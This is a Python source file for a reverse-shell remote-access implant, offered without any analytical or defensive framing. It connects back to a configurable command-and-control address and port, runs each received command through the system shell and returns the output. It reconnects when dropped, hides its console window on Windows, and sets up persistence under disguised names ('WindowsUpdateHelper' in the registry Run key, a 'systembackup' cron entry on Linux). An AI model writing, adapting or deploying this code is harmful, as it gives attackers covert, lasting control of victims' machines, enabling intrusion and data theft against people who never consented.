import socket
import subprocess
import os
import sys
import platform
import time
import base64

HOST = "192.168.244.130"   # <-- Your C2 IP here
PORT = 4444              # <-- Your C2 port here
RECONNECT_DELAY = 5      # Seconds before reconnect if dropped

def connect():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((HOST, PORT))
            while True:
                cmd = s.recv(1024).decode("utf-8", errors="ignore")
                if not cmd:
                    break
                if cmd.lower() == "exit":
                    s.close()
                    sys.exit(0)
                if cmd.lower().startswith("cd "):
                    try:
                        os.chdir(cmd[3:].strip())
                        s.send(b"[+] Directory changed\n")
                    except Exception as e:
                        s.send(f"[-] {e}\n".encode())
                    continue
                # Execute command
                try:
                    output = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30)
                    s.send(output + b"\n")
                except subprocess.TimeoutExpired:
                    s.send(b"[-] Command timed out\n")
                except Exception as e:
                    s.send(f"[-] {e}\n".encode())
        except Exception:
            time.sleep(RECONNECT_DELAY)
            continue

def persist():
    """Add persistence (Windows / Linux)"""
    if platform.system() == "Windows":
        import winreg
        key = winreg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        try:
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(handle, "WindowsUpdateHelper", 0, winreg.REG_SZ, sys.executable + " " + os.path.abspath(__file__))
            winreg.CloseKey(handle)
        except:
            pass
    elif platform.system() == "Linux":
        cron = f"@reboot {sys.executable} {os.path.abspath(__file__)} &"
        try:
            with open("/etc/cron.d/systembackup", "w") as f:
                f.write(cron)
        except:
            # User crontab fallback
            try:
                subprocess.Popen(f'(crontab -l 2>/dev/null; echo "{cron}") | crontab -', shell=True)
            except:
                pass

if __name__ == "__main__":
    # Hide console on Windows
    if platform.system() == "Windows":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    persist()
    connect()